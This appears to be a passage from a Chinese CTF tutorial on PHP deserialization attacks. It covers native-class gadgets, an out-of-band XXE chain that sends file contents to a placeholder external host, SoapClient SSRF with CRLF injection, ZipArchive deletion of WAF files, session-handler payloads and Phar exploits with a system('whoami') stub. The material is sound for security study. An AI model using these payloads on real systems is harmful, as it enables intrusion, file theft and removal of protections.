`GlobIterator`: 自带 Glob 模式匹配，不需要伪协议。

##### DirectoryIterator / FilesystemIterator (配合 glob 协议)

```
<?php
$Phantom = new DirectoryIterator("glob:///*");
foreach ($Phantom as $Phantom1) {
    // 能够遍历输出所有匹配的文件名
    echo $Phantom1 . "\n";
}
```

![](./images/46.webp)

##### GlobIterator (自带模式匹配)

```
<?php
// 查找目录下名字包含 flag 的文件
$Phantom = new GlobIterator("*flag*");
foreach ($Phantom as $Phantom1) {
    echo $Phantom1 . "\n";
}
```

![](./images/47.webp)

#### 文件内容读取 (SplFileObject)

**涉及类：**

`SplFileObject`

`SplTempFileObject` (较少用，但原理类似)

**利用原理：**`SplFileObject` 是为文件提供面向对象接口的类。它允许将文件当作对象来处理，可以直接遍历读取文件内容。这在无法使用 `file_get_contents` 但能反序列化该类时非常有用。

##### 敏感文件读取

```
<?php
$Phantom = new SplFileObject('C:/Windows/System32/drivers/etc/hosts');
// 遍历读取每一行
foreach ($Phantom as $Phantom1) {
    echo $Phantom1;
}
```

![](./images/48.webp)

#### XXE (XML 外部实体注入)

**涉及类：**

`SimpleXMLElement`

**利用原理：**`SimpleXMLElement` 用于解析 XML。其构造函数的第三个参数 `data_is_url` 如果设置为 `true`，且系统开启了外部实体加载（需要配合 `LIBXML_NOENT` 常量），则可以发起外部请求，造成 XXE 或 SSRF。

![](./images/49.webp)

##### 读文件

evil.xml

```
<?xml version="1.0"?>
<!DOCTYPE ANY[
<!ENTITY % remote SYSTEM "http://xxx.xxx.xxx.xxx/send.xml">
%remote;
%all;
%send;
]>
```

send.xml

```
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">
<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'http://xxx.xxx.xxx.xxx/send.php?file=%file;'>">
```

send.php

```
<?php
file_put_contents("result.txt", $_GET['file']) ;
?>
```

恶意代码

```
$x=new SimpleXMLElement("http://xxx.xxx.xxx.xxx/evil.xml",2,true);
```

#### SSRF (SoapClient)

**涉及类：**

`SoapClient`

**利用原理：** 利用 `SoapClient` 的 `__call` 方法。当调用一个不存在的方法时，`__call` 会根据构造函数中定义的 `location` 发送一个 SOAP 请求（HTTP POST）。

##### 基础 SSRF

```
<?php
$a = new SoapClient(null,array('uri'=>'bbb', 'location'=>'http://127.0.0.1:6888/'));
$b = serialize($a);
echo $b;
$c = unserialize($b);
$c->not_exists_function();
```

##### CRLF 注入

```
<?php
$target = 'http://127.0.0.1:6888';
$post_string = 'token=ly0n';
$headers = array(
    'X-Forwarded-For: 127.0.0.1',
    );
$b = new SoapClient(null,array('location' => $target,'user_agent'=>'ly0n^^Content-Type: application/x-www-form-urlencoded^^'.join('^^',$headers).'^^Content-Length: '.(string)strlen($post_string).'^^^^'.$post_string,'uri'      => "aaab"));

$aaa = serialize($b);
$aaa = str_replace('^^',"\r\n",$aaa);
$aaa = str_replace('&','&',$aaa);
echo $aaa;

$c = unserialize($aaa);
$c->not_exists_function();
?>
```

#### 反序列化链跳板 (Phar 家族)

**涉及类：**

`Phar`

`PharData`

`PharFileInfo`

`PharException`

**利用原理：** 这些类在你的列表中主要是有 `__destruct` 和 `__wakeup`。 虽然它们本身不直接提供“读文件”或“执行命令”的功能，但 `Phar` 归档文件在被文件系统函数（如 `file_exists`, `is_dir`, `file_get_contents` 等）通过 `phar://` 伪协议解析时，会**自动反序列化**归档内部的 Metadata。

这意味着：如果你控制了文件名参数，但找不到 `unserialize()` 函数，你可以上传一个伪造的 `.phar` 文件（可以改名为 `.jpg`），然后利用 `phar://./upload/Phantom.jpg` 去触发反序列化漏洞。

#### ZipArchive 类利用 (文件删除)

`ZipArchive::open` 方法的第二个参数若设置为 `ZipArchive::OVERWRITE` (常量值为8)，会覆盖（清空/删除）指定文件。常用于删除WAF文件 (`.htaccess` 或 `waf.php`)

```
<?php
$Phantom = new ZipArchive();
$Phantom->open('1.txt', 8);
echo serialize($Phantom);
```

![](./images/50.webp)

### session反序列化

seeion反序列化，除了入口与payload格式有区别以外，其他的都与普通反序列化差不多

PHP Session 反序列化漏洞的本质差异在于：**写入 Session 数据时使用的序列化引擎**与**读取 Session 数据时使用的反序列化引擎**不一致。

当攻击者能够控制 Session 中的一部分内容，并构造特殊的字符（主要是竖线 `|`），就可以利用引擎解析格式的差异，欺骗PHP将我们构造的字符串识别为对象并进行反序列化。

#### PHP 的三种 Session 序列化引擎

|  |  |  |
| --- | --- | --- |
| **处理器名称** | **存储格式示例 (键名为 user, 键值为 Phantom)** | **特性描述** |
| **php** | user | s:7:”Phantom”; |
| **php_serialize** | `a:1:{s:4:"user";s:7:"Phantom";}` | PHP 5.5.4+ 引入。标准的 `serialize()` 格式，**不**使用 |
| **php_binary** | `\x04user...` | 键名的长度对应的 ASCII 字符 + 键名 + 序列化值。（利用较少） |

如果是 `php_serialize` 写入，但用 `php` 引擎读取，`php` 引擎会把内容中的 `|` 当作键值分隔符。

简单总结来说

|  |  |  |  |
| --- | --- | --- | --- |
| **攻击场景** | **核心前置条件** | **Payload 原始格式 (Raw String)** | **注入位置** |
| **引擎配置不一致**  (Handler Mismatch) | **存储**: `php_serialize`  **读取**: `php`  **变量**: 可控 | `|O:7:"User":1:{...}` | `$_GET` / `$_POST` 变量  (赋值给 `$_SESSION`) |
| **Upload Progress**  (竞争条件) | **配置**: `enabled=On`  **读取**: `php`  **变量**: 无需可控 | `|O:7:"User":1:{...}` | POST 请求体中的  `PHP_SESSION_UPLOAD_PROGRESS` 值 |

#### **例题**

![](./images/51.webp)

![](./images/52.webp)

通过index得知，想要输出flag需要满足name和her的值相等的条件

可以用前面提到的php引用来实现这个条件

![](https://cdn.nlark.com/yuque/0/2026/png/44105438/1767358819218-3271455b-f79d-4d62-a054-a7560ba8700c.png)

我们把得到的payload使用|来分隔

![](./images/53.webp)

![](./images/54.webp)

### phar反序列化

#### 简介

Phar反序列化不依赖unserialize()函数进行反序列化。而是构造phar文件，以序列化的形式存储用户自定义的meta-data这一特性，`phar_parse_metadata`在解析meta数据时，会调用`php_var_unserialize`进行反序列化操作。具体解析代码。该方法需要在文件系统函数（file_exits()、is_dir()等）参数可控的情况下，配合phar://伪协议直接进行反序列化。**即本地构造phar文件把恶意代码本地序列化好，再通过文件上传功能点上传phar文件至目标网站，最后用phar协议配合文件系统函数反序列化phar文件，达到预期目的。**

#### **phar文件**

**phar**文件是一种打包形式，把php代码和其他资源（图像、表等）捆绑到一个归档文件中来实现应用程序和库的开发，跟jar文件差不多。本质上是一个压缩文件，会议序列化的形式存储用户在自定义的meta-**data**内的内容

![](./images/55.webp)

#### 文件结构

```
stub:phar文件的标志，必须以 xxx __HALT_COMPILER();?> 结尾，否则无法识别。xxx可以为自定义内容。
//简单地说就是告诉系统自己是一个什么样的文件,声明文件后缀

manifest:phar文件本质上是一种压缩文件，其中每个被压缩文件的权限、属性等信息都放在这部分。这部分还会以序列化的形式存储用户自定义的meta-data，这是漏洞利用最核心的地方。
//存放序列化的内容

content:被压缩文件的内容

signature (可空):签名，放在末尾。
```

![](./images/56.webp)

#### 生成phar文件

```
<?php
$phar = new Phar('exploit.phar');
$phar->startBuffering();

$stub = <<<'STUB'
<?php
    system('whoami');
    __HALT_COMPILER();
?>
STUB;

$phar->setStub($stub);
$phar->addFromString('test.txt', 'test');
$phar->stopBuffering();

?>
```

![](./images/57.webp)

#### php特性

详细原理见

<https://fushuling.com/index.php/2025/07/30/%E5%BD%93include%E9%82%82%E9%80%85phar-deadsecctf2025-baby-web>

当我们include phar文件时，php会自动解压这个压缩文件，所以最后相当于是直接include这个phar文件

![](./images/58.webp)

我们完全不需要保证最后include的是一个xxx.phar.gzip文件，只要文件名里有.phar即可，所以说无论我们是include 1.phar.png还是1.phar.html均可以正常rce

![](./images/59.webp)

甚至只要包含的路径里带了.phar这几个字就能解析 哪怕是目录也行

![](./images/60.webp)

#### Phar反序列化漏洞原理

`manifest`压缩文件的属性等信息，以序列化存储，存在一段序列化的字符串

调用`phar`伪协议，可读取`.phar`文件

`phar`协议解析文件时，会自动触发对`manifest`字段的序列化字符串进行反序列化

`phar`需要满足 PHP >= 5.2，在`php.ini`中将`phar.readonly`设为`Off`

以下是这个漏洞受到影响的函数（即可以使用`phar`伪协议读取`.phar`文件的函数）

![](./images/61.webp)

##### 例题

![](./images/62.webp)

![](./images/63.webp)

这道题md5_file()函数配合phar://伪协议可以触发反序列化

并且upload.php可以上传图片文件

这个时候可以利用之前提过的php特性

将.phar文件重命名为.jpg 使用phar://协议时仍会识别为phar文件

```
<?php
class TestObject {
}
$phar = new Phar('exploit.phar.jpg');
$phar->startBuffering();
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$obj = new TestObject();
$phar->setMetadata($obj);
$phar->addFromString('test.txt', 'text');
$phar->stopBuffering();
?>
```

![](./images/64.webp)

![](./images/65.webp)
